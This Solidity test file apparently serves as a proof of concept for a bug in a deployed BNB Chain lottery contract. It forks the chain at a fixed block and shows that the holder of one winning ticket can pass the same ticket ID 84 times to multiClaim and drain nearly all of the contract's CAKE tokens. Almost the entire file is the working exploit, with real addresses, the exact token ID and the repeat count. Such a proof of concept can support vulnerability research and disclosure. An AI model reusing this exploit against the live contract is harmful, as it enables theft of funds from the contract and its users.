// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function prank(address) external;
}
interface IERC20 { function balanceOf(address) external view returns (uint256); }
interface ILotteryV1 {
    function multiClaim(uint256[] calldata tickets) external;
    function getRewardView(uint256 tokenId) external view returns (uint256);
    function issueIndex() external view returns (uint256);
}
interface ILotteryNFT {
    function getClaimStatus(uint256 tokenId) external view returns (bool);
    function ownerOf(uint256 tokenId) external view returns (address);
}
contract Ex320LiveTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant V1=0x3C3f2049cc17C136a604bE23cF7E42745edf3b91;
    address constant NFT=0x5e74094Cd416f55179DBd0E45b1a8ED030e396A1;
    address constant CAKE=0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82;
    address constant OWNER=0x5baF7bEA3f252F9AA1eD70C2E506E72E49b4a3F9;
    address constant ATTACKER=0x1111111111111111111111111111111111111111;
    uint256 constant WIN=2176941;
    function setUp() public { vm.createSelectFork("https://bsc-rpc.publicnode.com", 142280124); }
    function _ids(uint256 tok,uint256 n) internal pure returns(uint256[] memory a){a=new uint256[](n);for(uint256 i=0;i<n;i++)a[i]=tok;}
    function test_pinned_state() public view {
        require(ILotteryV1(V1).issueIndex()==499,"issue");
        require(ILotteryNFT(NFT).ownerOf(WIN)==OWNER,"owner");
        require(!ILotteryNFT(NFT).getClaimStatus(WIN),"unclaimed");
        require(ILotteryV1(V1).getRewardView(WIN)==9623165759637800000,"reward");
        require(IERC20(CAKE).balanceOf(V1)==817465310335513216964,"bal");
    }
    function test_owner_duplicate_drains() public {
        uint256 beforeBal=IERC20(CAKE).balanceOf(V1);
        vm.prank(OWNER); ILotteryV1(V1).multiClaim(_ids(WIN,84));
        require(beforeBal-IERC20(CAKE).balanceOf(V1)==9623165759637800000*84,"drain");
        require(IERC20(CAKE).balanceOf(V1)==9119386525938016964,"residual");
        require(ILotteryNFT(NFT).getClaimStatus(WIN),"claimed");
    }
    function test_85_reverts() public {
        vm.prank(OWNER); (bool ok,)=V1.call(abi.encodeWithSignature("multiClaim(uint256[])",_ids(WIN,85)));
        require(!ok,"85 reverts");
    }
    function test_nonowner_reverts() public {
        vm.prank(ATTACKER); (bool ok,)=V1.call(abi.encodeWithSignature("multiClaim(uint256[])",_ids(WIN,2)));
        require(!ok,"nonowner reverts");
    }
}
